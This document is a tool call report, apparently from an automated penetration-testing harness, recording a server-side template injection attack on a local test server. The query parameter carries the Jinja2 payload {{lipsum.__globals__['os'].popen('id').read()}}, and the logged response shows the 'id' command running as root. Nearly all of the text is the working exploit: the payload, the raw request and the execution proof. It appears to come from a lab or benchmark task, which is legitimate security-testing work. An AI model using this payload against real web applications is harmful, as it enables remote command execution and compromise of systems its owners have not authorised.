# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: ssti_lipsum_globals_rce
- **Call ID**: 3IwvBMbaUYHd8XORRw6RGOUWKZ8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: uid=
method: GET
query-params: username={{lipsum.__globals__['os'].popen('id').read()}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32828/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32828/)
[info] request packet (255 bytes):
GET /?username=%7B%7Blipsum.__globals__%5B%27os%27%5D.popen%28%27id%27%29.read%28%29%7D%7D HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32828 is open
[info] dns: 109ns, connect: 205.796µs, server: 29.636194ms, total: 30.154759ms
[info] response: HTTP/1.1 200 OK (body size: 48)
[info] request packet [size:255] saved to /home/djx/yakit-projects/temp/http-request-2879415357.txt
[info] response packet [size:181] saved to /home/djx/yakit-projects/temp/http-response-1862898314.txt
[info] response packet (181 bytes):
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 09:51:48 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 48

Welcome uid=0(root) gid=0(root) groups=0(root)
!
[info] searching keyword pattern: uid=
[info] keyword match:
   4 | content-type: text/html; charset=utf-8
   5 | Content-Length: 48
   6 | 
   7 > Welcome uid=0(root) gid=0(root) groups=0(root)
                ^~~~~                                
   8 | !

``````````

## STDERR

(empty)
